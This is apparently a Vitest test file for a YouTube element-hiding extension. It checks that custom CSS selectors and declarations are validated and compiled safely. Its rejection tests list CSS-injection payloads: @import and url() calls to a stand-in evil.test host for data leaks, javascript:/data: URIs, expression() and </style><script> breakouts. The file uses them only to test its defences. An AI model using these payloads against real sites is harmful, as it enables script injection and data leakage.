import { describe, expect, it } from 'vitest';
import {
  compileElementCss,
  createCustomElementRule,
  createDefaultElementControllerSettings,
  validateCustomDeclaration,
  validateCustomSelector,
} from '@features/elements/index.js';

describe('validateCustomSelector - Security & Syntax', () => {
  it('accepts valid standard and YouTube custom-element CSS selectors', () => {
    const validSelectors = [
      'ytd-reel-shelf-renderer',
      'ytd-browse[page-subtype="home"] ytd-rich-shelf-renderer[is-shorts]',
      '.ytp-ce-element, .ytp-cards-teaser',
      'ytd-watch-metadata #merch-shelf > div.card',
      'a[href*="/@veritasium"]',
      'ytd-rich-section-renderer:has(ytd-rich-shelf-renderer[is-shorts])',
      'ytd-video-renderer:not([is-live])',
    ];

    for (const sel of validSelectors) {
      const result = validateCustomSelector(sel);
      expect(result.valid, `Expected "${sel}" to be valid, got: ${result.reason}`).toBe(true);
      expect(result.sanitized).toBe(sel.trim());
    }
  });

  it('rejects CSS injection and rule-breakout payloads', () => {
    const maliciousPayloads = [
      'div { display: block }',
      'div} body { background: red }',
      'div; @import url("https://evil.test/exfil.css")',
      '@import "https://evil.test/a.css"',
      '@import url(https://evil.test/a.css)',
      '@charset "UTF-8"',
      '@media screen',
      'div[style*="url(https://evil.test)"]',
      'div[bg="URL (https://evil.test/leak)"]',
      'div[x="image-set(a.png 1x)"]',
      'div[x="expression(alert(1))"]',
      'a[href="javascript:alert(1)"]',
      'a[href="vbscript:msgbox(1)"]',
      'a[href="data:text/html,<script>alert(1)</script>"]',
      'div[x="behavior:url(x.htc)"]',
      'div[x="-moz-binding:foo"]',
      'div</style><script>alert(1)</script>',
      'div</STYLE>',
      'div<script>',
      'div /* comment */',
      'div\\75\\72\\6c\\28https://evil.test\\29',
      'div\nbody',
      'div\u0000span',
      '@unknown-rule',
    ];

    for (const payload of maliciousPayloads) {
      const result = validateCustomSelector(payload);
      expect(result.valid, `Expected malicious payload "${payload}" to be REJECTED`).toBe(false);
      expect(result.sanitized).toBe('');
      expect(result.reason).toBeTruthy();
    }
  });

  it('rejects empty, overly long, or syntactically invalid CSS selectors', () => {
    const invalidSelectors = [
      '',
      '   ',
      'a'.repeat(501),
      'div[attr="unclosed]',
      'div:not(.foo',
      'div))',
      'div[attr=val]]',
      'div, ',
      ', div',
      'div >',
      '> div',
      'div..broken',
      '123invalid',
    ];

    for (const sel of invalidSelectors) {
      const result = validateCustomSelector(sel);
      expect(result.valid, `Expected invalid selector "${sel.slice(0, 40)}" to be rejected`).toBe(
        false,
      );
    }
  });
});

describe('validateCustomDeclaration', () => {
  it('accepts safe visual declarations and rejects injection attempts', () => {
    expect(validateCustomDeclaration('opacity: 0.4 !important;').valid).toBe(true);
    expect(
      validateCustomDeclaration('filter: blur(8px) !important; transition: filter 0.2s ease !important;')
        .valid,
    ).toBe(true);

    expect(validateCustomDeclaration('background: url(https://evil.test/leak)').valid).toBe(false);
    expect(validateCustomDeclaration('width: expression(alert(1))').valid).toBe(false);
    expect(validateCustomDeclaration('color: red; } body { display: none').valid).toBe(false);
    expect(validateCustomDeclaration('color: red </style>').valid).toBe(false);
  });
});

describe('compileElementCss', () => {
  it('returns empty string when no rules are enabled or when master enabled is false', () => {
    const empty = createDefaultElementControllerSettings();
    expect(compileElementCss(empty)).toBe('');

    const disabled = {
      ...empty,
      enabled: false,
      enabledRuleIds: ['comments_entire_section', 'home_shorts_shelf'],
      homeGridColumns: 4,
    };
    expect(compileElementCss(disabled)).toBe('');
  });

  it('compiles hide, blur, dim, custom, and companion rules into one stylesheet', () => {
    const settings = {
      ...createDefaultElementControllerSettings(),
      enabled: true,
      enabledRuleIds: [
        'comments_entire_section',
        'home_thumbnails_blur',
        'home_watched_videos_dim',
        'header_gradient_border',
        'watch_sidebar_entire',
      ],
    };

    const css = compileElementCss(settings);
    expect(css).toContain('ytd-comments#comments');
    expect(css).toContain('display: none !important;');
    expect(css).toContain('filter: blur(14px) !important;');
    expect(css).toContain('opacity: 0.25 !important;');
    expect(css).toContain('backdrop-filter: none !important;');
    // Companion rule for centering player when right sidebar is hidden
    expect(css).toContain('justify-content: center !important;');
    expect(css).toContain('margin-left: auto !important;');
  });

  it('deduplicates repeated selectors and ignores tampered malicious custom rules', () => {
    const validRule = createCustomElementRule('ytd-promo-renderer', 'Promo');
    expect(validRule.ok).toBe(true);
    if (!validRule.ok) return;

    const settings = {
      ...createDefaultElementControllerSettings(),
      enabled: true,
      enabledRuleIds: ['sidebar_shorts_link', 'shorts_nav_tabs'],
      customRules: [
        validRule.rule,
        {
          id: 'disabled-1',
          label: 'Disabled',
          selector: '#should-not-appear',
          enabled: false,
          cssMode: 'hide' as const,
          createdAt: 1,
        },
        {
          id: 'evil-1',
          label: 'Tampered',
          selector: 'div} body { background: url(https://evil.test/x) }',
          enabled: true,
          cssMode: 'hide' as const,
          createdAt: 2,
        },
      ],
    };

    const css = compileElementCss(settings);
    expect(css).toContain('ytd-promo-renderer');
    expect(css).not.toContain('#should-not-appear');
    expect(css).not.toContain('evil.test');

    // Duplicate selector `ytd-guide-entry-renderer:has(a[title="Shorts"])` appears only once
    const occurrences = css.split('ytd-guide-entry-renderer:has(a[title="Shorts"])').length - 1;
    expect(occurrences).toBe(1);
  });

  it('compiles Home grid columns override cleanly for 3, 4, 5, and 6 columns', () => {
    for (const cols of [3, 4, 5, 6] as const) {
      const settings = {
        ...createDefaultElementControllerSettings(),
        enabled: true,
        homeGridColumns: cols,
      };
      const css = compileElementCss(settings);
      expect(css).toContain(`--ytd-rich-grid-items-per-row: ${cols} !important;`);
      expect(css).toContain(`calc(100% / ${cols}`);
    }
  });
});
